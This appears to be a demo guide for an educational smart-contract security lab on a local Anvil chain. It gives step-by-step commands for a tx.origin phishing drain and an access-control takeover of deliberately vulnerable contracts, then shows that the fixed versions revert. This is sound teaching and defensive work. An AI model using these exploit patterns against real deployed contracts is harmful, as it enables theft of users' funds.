# EtherShield - Live demo on Anvil

Everything runs on a local Anvil node with fake ETH. The private keys used here are
Anvil's public default test keys (they hold no real value). Never use a real key.

## 0. Prepare (2 terminals, both inside the EtherShield folder)

**Terminal 1** - start the local blockchain and leave it running:

    anvil

**Terminal 2** - set some shell variables (Anvil's default accounts):

    MNEMONIC="test test test test test test test test test test test junk"
    OWNER_KEY=$(cast wallet private-key "$MNEMONIC" 0)
    HACKER_KEY=$(cast wallet private-key "$MNEMONIC" 1)
    HACKER=$(cast wallet address $HACKER_KEY)
    RPC=http://127.0.0.1:8545

## 1. Deploy all lab contracts

    forge script script/Deploy.s.sol --rpc-url $RPC --private-key $OWNER_KEY --broadcast

The script prints the address of every contract. On a freshly started Anvil they are always:

    VULN_VAULT=0x5FbDB2315678afecb367f032d93F642f64180aa3
    FIXED_VAULT=0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512
    VULN_TREASURY=0xDc64a140Aa3E981100a9becA4E685f962f0cF6C9
    FIXED_TREASURY=0x5FC8d32690cc91D4c39d9d3abcBD16989F875707
    VULN_WALLET=0x2279B7A0a67DB372996a5FaB50D91eAA73d2eBe6
    FIXED_WALLET=0x8A791620dd6260079BF849Dc5567aDC3F2FdC318

(If yours differ, restart Anvil or copy the addresses from the script output.)

## 2. Live attack 1 - tx.origin phishing

    cast balance $VULN_WALLET --ether --rpc-url $RPC        # 10 ETH
    cast balance $HACKER --ether --rpc-url $RPC             # 10000 ETH

The hacker deploys the phishing contract against the vulnerable wallet:

    forge create src/attackers/TxOriginAttacker.sol:TxOriginAttacker --rpc-url $RPC --private-key $HACKER_KEY --broadcast --constructor-args $VULN_WALLET

Copy the "Deployed to" address:

    ATTACKER=<deployed address>

The owner is tricked into calling the bait (a real transaction signed by the owner):

    cast send $ATTACKER "claimReward()" --rpc-url $RPC --private-key $OWNER_KEY

    cast balance $VULN_WALLET --ether --rpc-url $RPC        # 0 ETH  -> drained
    cast balance $HACKER --ether --rpc-url $RPC             # ~10010 ETH

Same attack against the fixed wallet:

    forge create src/attackers/TxOriginAttacker.sol:TxOriginAttacker --rpc-url $RPC --private-key $HACKER_KEY --broadcast --constructor-args $FIXED_WALLET
    ATTACKER2=<deployed address>
    cast send $ATTACKER2 "claimReward()" --rpc-url $RPC --private-key $OWNER_KEY
    # -> Error: execution reverted: not owner
    cast balance $FIXED_WALLET --ether --rpc-url $RPC       # still 10 ETH

## 3. Live attack 2 - broken access control

    cast call $VULN_TREASURY "owner()(address)" --rpc-url $RPC       # the deployer
    cast send $VULN_TREASURY "setOwner(address)" $HACKER --rpc-url $RPC --private-key $HACKER_KEY
    cast send $VULN_TREASURY "emergencyWithdraw()" --rpc-url $RPC --private-key $HACKER_KEY
    cast balance $VULN_TREASURY --ether --rpc-url $RPC               # 0 ETH -> stolen

Against the fixed treasury:

    cast send $FIXED_TREASURY "emergencyWithdraw()" --rpc-url $RPC --private-key $HACKER_KEY
    # -> reverts with AccessControlUnauthorizedAccount (the hacker has no admin role)

## 4. All six vulnerabilities with the automated tests

Each suite contains the exploit (before fix) and the protection tests (after fix):

    forge test --match-contract ReentrancyTest -vv
    forge test --match-contract AccessControlTest -vv
    forge test --match-contract TxOriginTest -vv
    forge test --match-contract SignatureReplayTest -vv
    forge test --match-contract FrontRunningTest -vv
    forge test --match-contract DoSTest -vv

To show the full call trace of one attack (who calls whom, with how much ETH):

    forge test --match-test test_exploit_drains_vulnerable_vault -vvvv

Invariant tests (thousands of random calls on the fixed contracts):

    forge test --match-path "test/invariant/*" -vv

Everything at once:

    forge test

## 5. Static analysis

    slither . --filter-paths "lib|test|script"

The results and their classification are in docs/audit_report.md and docs/slither_report.md.
